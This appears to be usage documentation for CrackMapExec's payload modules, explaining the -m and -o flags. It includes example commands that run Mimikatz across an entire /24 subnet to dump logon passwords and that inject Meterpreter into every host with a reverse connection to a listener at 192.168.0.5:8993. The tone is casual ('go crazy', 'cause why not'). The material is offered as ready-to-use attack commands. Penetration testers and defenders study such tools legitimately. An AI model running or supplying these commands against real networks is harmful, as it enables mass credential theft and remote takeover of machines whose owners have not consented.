#Using Payload Modules

All available modules are located in the [modules](https://github.com/byt3bl33d3r/CrackMapExec/tree/master/modules) directory. To use a module, use the ```-m``` flag to specify the path to the module and the ```-o``` flag to specify any module options.

##Viewing module description and available options
Use the ```--module-info``` flag to view the modules description and available options:
```
#~ python crackmapexec.py -m modules/credentials/mimikatz.py --module-info
03-28-2016 00:38:38 [*] Mimikatz module description:

        Executes PowerSploit's Invoke-Mimikatz.ps1 script
        Module by @byt3bl33d3r
    
03-28-2016 00:38:38 [*] Mimikatz module options:

           COMMAND Mimikatz command to execute (default: 'sekurlsa::logonpasswords')
```
Any option with a default value does not have to be specified with the ```-o``` flag

##Module options
Module options are specified with the ```-o``` flag. All options are specified in the form of ```KEY=value``` (msfvenom style)

##Example
In this example we go crazy and Mimikatz a whole /24 subnet:
```
python crackmapexec.py 192.168.0.0/24 -u username -p password -m modules/credentials/mimikatz.py
```

In this example we shell a whole /24 subnet (cause why not):
```
python crackmapexec.py 192.168.0.0/24 -u username -p password -m modules/code_execution/meterpreter_inject.py -o LHOST=192.168.0.5 LPORT=8993
```

